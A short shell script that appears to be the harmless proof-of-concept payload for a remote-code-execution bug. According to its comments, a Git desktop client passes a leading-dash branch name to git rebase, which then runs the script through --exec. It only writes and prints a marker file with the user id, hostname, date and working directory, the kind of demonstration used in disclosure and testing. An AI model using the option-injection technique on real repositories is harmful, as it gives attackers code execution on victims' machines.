#!/bin/sh
# This script is executed by git rebase --exec when Desktop
# passes the leading-dash branch name without option terminator.
# It only writes a marker file — no destructive action.
printf '=== DESKTOP REBASE RCE ===\n' > DESKTOP_REBASE_RCE_MARKER
printf 'Executed by: %s\n' "$(id)" >> DESKTOP_REBASE_RCE_MARKER
printf 'Hostname: %s\n' "$(hostname)" >> DESKTOP_REBASE_RCE_MARKER
printf 'Date: %s\n' "$(date)" >> DESKTOP_REBASE_RCE_MARKER
printf 'Working dir: %s\n' "$(pwd)" >> DESKTOP_REBASE_RCE_MARKER
cat DESKTOP_REBASE_RCE_MARKER
